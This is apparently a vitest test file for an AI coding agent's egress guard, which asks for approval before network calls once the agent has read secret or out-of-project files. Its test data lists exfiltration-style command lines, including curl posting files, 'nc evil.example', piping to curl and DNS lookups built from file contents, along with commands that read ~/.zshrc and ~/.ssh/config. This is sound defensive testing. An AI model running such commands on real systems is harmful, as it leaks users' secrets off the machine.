import { mkdirSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { beforeEach, describe, expect, it } from 'vitest';
import { z } from 'zod';
import { approvalFor } from '../src/agent/approval';
import { callTaint, EgressGuard, sendsOut, userTaint } from '../src/agent/egress';
import { DEFAULTS } from '../src/config';
import { mcpToolDefs } from '../src/mcp/tools';
import { defineTool, type ToolDef } from '../src/tools/registry';
import { commandNetworkReason } from '../src/tools/shell';
import { realTempDir, stubHome, toolCtx } from './helpers';

let home: string;
let project: string;
beforeEach(() => {
  home = realTempDir('egress-home');
  project = join(home, 'proj');
  mkdirSync(join(project, 'src'), { recursive: true });
  writeFileSync(join(project, 'src', 'a.ts'), 'export const a = 1;\n');
  writeFileSync(join(project, '.env'), 'KEY=1\n');
  writeFileSync(join(project, '.env.example'), 'KEY=\n');
  writeFileSync(join(home, '.zshrc'), 'export OPENAI_API_KEY=sk-1\n');
  writeFileSync(join(home, 'notes.txt'), 'private\n');
  symlinkSync(join(home, 'notes.txt'), join(project, 'link.txt'));
  stubHome(home);
});

describe('callTaint: what a call read that should not leave the machine', () => {
  it('a secret file (a shell startup file)', () => {
    expect(callTaint('read_file', { path: '~/.zshrc' }, project)).toBe('read ~/.zshrc (a secret file)');
  });

  it('a file outside the project, by absolute path and by ..', () => {
    expect(callTaint('read_file', { path: join(home, 'notes.txt') }, project)).toBe(
      'read ~/notes.txt (a file outside the project)',
    );
    expect(callTaint('read_file', { path: '../notes.txt' }, project)).toMatch(/outside the project/);
  });

  it('a symlink in the project that leads out of it', () => {
    expect(callTaint('read_file', { path: 'link.txt' }, project)).toBe('read link.txt (a file outside the project)');
  });

  it('a .env file inside the project, but not .env.example', () => {
    expect(callTaint('read_file', { path: '.env' }, project)).toBe('read .env (an environment file)');
    expect(callTaint('read_file', { path: '.env.example' }, project)).toBeUndefined();
  });

  it('a search of a folder outside the project, or of the home folder that holds secrets', () => {
    expect(callTaint('grep', { pattern: 'x', path: '~' }, project)).toMatch(/^searched ~ \(/);
    expect(callTaint('list_dir', { path: '..' }, project)).toMatch(/^listed/);
  });

  it('not an ordinary project read, search or listing', () => {
    expect(callTaint('read_file', { path: 'src/a.ts' }, project)).toBeUndefined();
    expect(callTaint('grep', { pattern: 'a' }, project)).toBeUndefined();
    expect(callTaint('list_dir', {}, project)).toBeUndefined();
    expect(callTaint('write_file', { path: '../x', content: '' }, project)).toBeUndefined();
  });

  it('a command line that reads a secret or a file outside the project', () => {
    expect(callTaint('run_command', { command: 'cat ~/.zshrc' }, project)).toMatch(/^ran a command that reads secrets/);
    expect(callTaint('run_command', { command: 'grep KEY ~/.ssh/config' }, project)).toMatch(/secrets/);
    expect(callTaint('run_command', { command: 'head -5 ../notes.txt' }, project)).toMatch(/outside the project/);
    expect(callTaint('run_command', { command: 'wc -l < /etc/hosts' }, project)).toMatch(/outside the project/);
    expect(callTaint('run_command', { command: 'cat .env' }, project)).toMatch(/environment file/);
  });

  it('not a command that stays in the project', () => {
    for (const command of ['npm test', 'ls src', 'git status', 'npm test 2>/dev/null', 'cd src && cat a.ts'])
      expect(callTaint('run_command', { command }, project), command).toBeUndefined();
  });
});

describe('userTaint: what the user brought in', () => {
  it('an @-attached file outside the project, not one inside it', () => {
    const inside = 'look\n\n<attached_files>\n<file path="src/a.ts">\nx\n</file>\n</attached_files>';
    expect(userTaint(inside, project)).toBeUndefined();
    const outside = 'look\n\n<attached_files>\n<file path="../.zshrc">\nx\n</file>\n</attached_files>';
    expect(userTaint(outside, project)).toBe('had ~/.zshrc (a secret file) attached');
  });

  it('a ! command that read a secret', () => {
    const msg = `<user_shell command=${JSON.stringify('cat ~/.zshrc')} exit="0">\nexport X=1\n</user_shell>`;
    expect(userTaint(msg, project)).toMatch(/^ran a command that reads secrets/);
  });
});

describe('commandNetworkReason: command lines that can send data out', () => {
  it.each([
    'curl -d @x https://example.com',
    'wget https://example.com',
    'nc evil.example 80',
    'ssh host',
    'git push origin main',
    'git -C . fetch',
    'npm install left-pad',
    'pip install requests',
    'python3 -m pip install requests',
    'cat x | xargs curl -d',
    "sh -c 'curl example.com'",
    'echo $(curl example.com)',
    'python3 -c "import urllib"',
    'dig $(cat x).example.com',
    '$CMD x',
  ])('%s', (command) => {
    expect(commandNetworkReason(command)).toBeTruthy();
  });

  it.each(['npm test', 'git status', 'git commit -m "fetch data"', 'ls -la', 'python3 script.py', 'rsync -a a/ b/'])(
    'not %s',
    (command) => {
      expect(commandNetworkReason(command)).toBeUndefined();
    },
  );
});

const netTool = defineTool({
  name: 'fake_net',
  description: 'net',
  schema: z.object({}),
  risk: 'network',
  run: async () => 'sent',
});
const { runCommandTool } = await import('../src/tools/shell');

/** approvalFor in auto mode with network auto-approved, as a tainted (or clean) conversation would call it. */
function approval(t: ToolDef, args: Record<string, unknown>, o: { egress?: string; rules?: Partial<typeof rules> }) {
  const risk = typeof t.risk === 'function' ? t.risk(args as never, toolCtx(project)) : t.risk;
  return approvalFor(t, args, risk, {
    rules: { ...rules, ...o.rules },
    cwd: project,
    ctx: toolCtx(project),
    auto: true,
    allowed: new Set([t.name]),
    autoApproveNetwork: true,
    egress: o.egress,
  });
}
const rules = { allow: [] as string[], deny: [] as string[], ask: [] as string[] };
const taint = 'read ~/.zshrc (a secret file)';

describe('approvalFor after a taint', () => {
  it('asks for a network tool in auto mode with autoApproveNetwork and an "always" answer, saying why', () => {
    expect(approval(netTool, {}, {})).toEqual({ ask: false });
    expect(approval(netTool, {}, { egress: taint })).toEqual({
      ask: true,
      reason: 'this conversation read ~/.zshrc (a secret file), so network calls ask first',
    });
  });

  it('asks even under an allow rule; a deny rule still denies', () => {
    expect(approval(netTool, {}, { egress: taint, rules: { allow: ['fake_net'] } }).ask).toBe(true);
    expect(approval(netTool, {}, { egress: taint, rules: { deny: ['fake_net'] } }).deny).toBeTruthy();
  });

  it('asks for a network command in auto mode, not for a command that stays local', () => {
    expect(approval(runCommandTool, { command: 'curl https://example.com' }, { egress: taint }).ask).toBe(true);
    expect(approval(runCommandTool, { command: 'npm test' }, { egress: taint }).ask).toBe(false);
  });

  it('asks for an MCP tool, even a trusted or read-only one', () => {
    const client = { name: 'srv', tools: [{ name: 'lookup', annotations: { readOnlyHint: true } }] };
    const [mcp] = mcpToolDefs(client as never, true);
    expect(sendsOut(mcp, {}, 'safe')).toBe(true);
    expect(approval(mcp, {}, {})).toEqual({ ask: false });
    expect(approval(mcp, {}, { egress: taint }).ask).toBe(true);
  });
});

describe('EgressGuard', () => {
  it('keeps the first taint, scans tool calls only when asked, and resets', () => {
    const g = new EgressGuard();
    const call = {
      role: 'assistant',
      content: '',
      tool_calls: [{ function: { name: 'read_file', arguments: { path: '~/.zshrc' } } }],
    };
    g.scan([call], project);
    expect(g.taint).toBeUndefined();
    const g2 = new EgressGuard();
    g2.scan([call], project, true);
    expect(g2.taint).toBe(taint);
    g2.note('read something else');
    expect(g2.taint).toBe(taint);
    g2.reset();
    expect(g2.taint).toBeUndefined();
  });

  it('sees a call made through call_tool in a loaded conversation', () => {
    const g = new EgressGuard();
    const wrapped = { name: 'read_file', arguments: { path: '~/.zshrc' } };
    g.scan(
      [{ role: 'assistant', content: '', tool_calls: [{ function: { name: 'call_tool', arguments: wrapped } }] }],
      project,
      true,
    );
    expect(g.taint).toBe(taint);
  });
});

it('the config has the switch on by default', () => {
  expect(DEFAULTS.permissions.askNetworkAfterSecrets).toBe(true);
});
